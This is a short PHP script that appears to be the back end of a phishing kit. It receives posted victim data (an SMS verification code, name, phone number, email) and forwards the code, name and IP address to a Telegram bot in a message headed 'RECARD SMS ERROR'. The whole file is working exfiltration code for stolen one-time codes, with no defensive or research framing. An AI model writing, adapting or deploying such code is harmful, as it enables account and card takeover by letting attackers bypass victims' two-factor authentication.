<?php
header('Content-Type: application/json');

// Include the master configuration
require_once 'telegram_config.php';

// Get JSON data
$input = json_decode(file_get_contents('php://input'), true);

if (!$input) {
    echo json_encode(['success' => false, 'message' => 'No data received']);
    exit;
}

$smsCode = isset($input['sms_code']) ? $input['sms_code'] : 'Not provided';
$phoneNumber = isset($input['phone_number']) ? $input['phone_number'] : 'Not provided';
$fullName = isset($input['full_name']) ? $input['full_name'] : 'Not provided';
$email = isset($input['email']) ? $input['email'] : 'Not provided';
$errorType = isset($input['error_type']) ? $input['error_type'] : 'not specified';

// Build message
$message = "🔄 RECARD SMS ERROR\n";
$message .= "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n";
$message .= "👤 Name: $fullName\n";
$message .= "🔑 New SMS Code: $smsCode\n";
$message .= "🌐 IP: " . ($_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'Unknown');
$message .= "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n";

// Send message using the shared function
$result = sendToTelegram($message);
echo json_encode($result);
?>